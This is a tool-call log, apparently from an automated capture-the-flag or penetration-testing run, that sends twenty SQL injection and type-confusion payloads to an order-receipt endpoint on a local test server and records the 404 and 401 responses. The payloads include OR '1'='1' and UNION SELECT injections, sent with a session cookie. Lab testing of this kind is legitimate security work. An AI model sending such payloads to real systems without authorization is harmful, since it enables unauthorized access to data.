# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: sqli_type_confusion_receipt
- **Call ID**: 3Ib2VFMkCdXya9tc55E8g5VAIpc

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32772
concurrent: 10
delay-seconds: 0
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.apL8ZQ.i3OuzfxuCoescuBL9sPhp__PyBc'
https: auto
max-body-size: 4096
method: GET
paths: |-
    /order/300123%27%20OR%20%271%27%3D%271/receipt
    /order/300123%27%20OR%20%271%27%3D%271--/receipt
    /order/300123%27%20AND%20%271%27%3D%271--/receipt
    /order/300123%27%3B%20SELECT%20*%20FROM%20orders--/receipt
    /order/300123%20UNION%20SELECT%201,2,%27flag%27/receipt
    /order/300123--/receipt
    /order/300123%23/receipt
    /order/300123%2A%2A/receipt
    /order/null/receipt
    /order//receipt
    /order/-1/receipt
    /order/0/receipt
    /order/1/receipt
    /order/true/receipt
    /order/300123.0/receipt
    /order/3e2/receipt
    /order/%27/receipt
    /order/%22/receipt
    /order/300123%27/receipt
    /order/300123%22/receipt
redirect-times: 0
regexp-match: flag|SQLITE|sqlite3|error|syntax|Traceback|500
timeout: 5
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 20
[info] Concurrency: 10, Delay: 0.00s, Timeout: 5s
[info] Starting concurrent batch requests...
[info] [9/20] /order/null/receipt -> Status: 404, Size: 207 bytes
[info] [10/20] /order//receipt -> Status: 404, Size: 207 bytes
[info] [6/20] /order/300123--/receipt -> Status: 404, Size: 207 bytes
[info] [7/20] /order/300123%23/receipt -> Status: 404, Size: 207 bytes
[info] [4/20] /order/300123%27%3B%20SELECT%20*%20FROM%20orders--/receipt -> Status: 404, Size: 207 bytes
[info] [8/20] /order/300123%2A%2A/receipt -> Status: 404, Size: 207 bytes
[info] [2/20] /order/300123%27%20OR%20%271%27%3D%271--/receipt -> Status: 404, Size: 207 bytes
[info] [11/20] /order/-1/receipt -> Status: 404, Size: 207 bytes
[info] [1/20] /order/300123%27%20OR%20%271%27%3D%271/receipt -> Status: 404, Size: 207 bytes
[info] [5/20] /order/300123%20UNION%20SELECT%201,2,%27flag%27/receipt -> Status: 404, Size: 207 bytes
[info] [3/20] /order/300123%27%20AND%20%271%27%3D%271--/receipt -> Status: 404, Size: 207 bytes
[info] [14/20] /order/true/receipt -> Status: 404, Size: 207 bytes
[info] [12/20] /order/0/receipt -> Status: 401, Size: 93 bytes
[info] [16/20] /order/3e2/receipt -> Status: 404, Size: 207 bytes
[info] [15/20] /order/300123.0/receipt -> Status: 404, Size: 207 bytes
[info] [17/20] /order/%27/receipt -> Status: 404, Size: 207 bytes
[info] [13/20] /order/1/receipt -> Status: 401, Size: 93 bytes
[info] [18/20] /order/%22/receipt -> Status: 404, Size: 207 bytes
[info] [19/20] /order/300123%27/receipt -> Status: 404, Size: 207 bytes
[info] [20/20] /order/300123%22/receipt -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 20, Success: 20, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-692685872.txt
[info] === Batch HTTP Request Results ===
Total Requests: 20
Successful: 20
Filtered: 0
Errors: 0

--- Request #9 ---
Path: /order/null/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #10 ---
Path: /order//receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #6 ---
Path: /order/300123--/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #7 ---
Path: /order/300123%23/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /order/300123%27%3B%20SELECT%20*%20FROM%20orders--/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #8 ---
Path: /order/300123%2A%2A/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: /order/300123%27%20OR%20%271%27%3D%271--/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #11 ---
Path: /order/-1/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #1 ---
Path: /order/300123%27%20OR%20%271%27%3D%271/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #5 ---
Path: /order/300123%20UNION%20SELECT%201,2,%27flag%27/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /order/300123%27%20AND%20%271%27%3D%271--/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #14 ---
Path: /order/true/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #12 ---
Path: /order/0/receipt
Status: 401
Size: 93 bytes
HTTPS: false
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 93

The order does not exist, or you are not the creator nor the archiver of the requested order.

--- Request #16 ---
Path: /order/3e2/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #15 ---
Path: /order/300123.0/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #17 ---
Path: /order/%27/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #13 ---
Path: /order/1/receipt
Status: 401
Size: 93 bytes
HTTPS: false
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 93

The order does not exist, or you are not the creator nor the archiver of the requested order.

--- Request #18 ---
Path: /order/%22/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #19 ---
Path: /order/300123%27/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #20 ---
Path: /order/300123%22/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 15:56:08 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 9      /order/null/receipt                                404      207       
[info] 10     /order//receipt                                    404      207       
[info] 6      /order/300123--/receipt                            404      207       
[info] 7      /order/300123%23/receipt                           404      207       
[info] 4      /order/300123%27%3B%20SELECT%20*%20FROM%20ord...   404      207       
[info] 8      /order/300123%2A%2A/receipt                        404      207       
[info] 2      /order/300123%27%20OR%20%271%27%3D%271--/receipt   404      207       
[info] 11     /order/-1/receipt                                  404      207       
[info] 1      /order/300123%27%20OR%20%271%27%3D%271/receipt     404      207       
[info] 5      /order/300123%20UNION%20SELECT%201,2,%27flag%...   404      207       
[info] 3      /order/300123%27%20AND%20%271%27%3D%271--/rec...   404      207       
[info] 14     /order/true/receipt                                404      207       
[info] 12     /order/0/receipt                                   401      93        
[info] 16     /order/3e2/receipt                                 404      207       
[info] 15     /order/300123.0/receipt                            404      207       
[info] 17     /order/%27/receipt                                 404      207       
[info] 13     /order/1/receipt                                   401      93        
[info] 18     /order/%22/receipt                                 404      207       
[info] 19     /order/300123%27/receipt                           404      207       
[info] 20     /order/300123%22/receipt                           404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
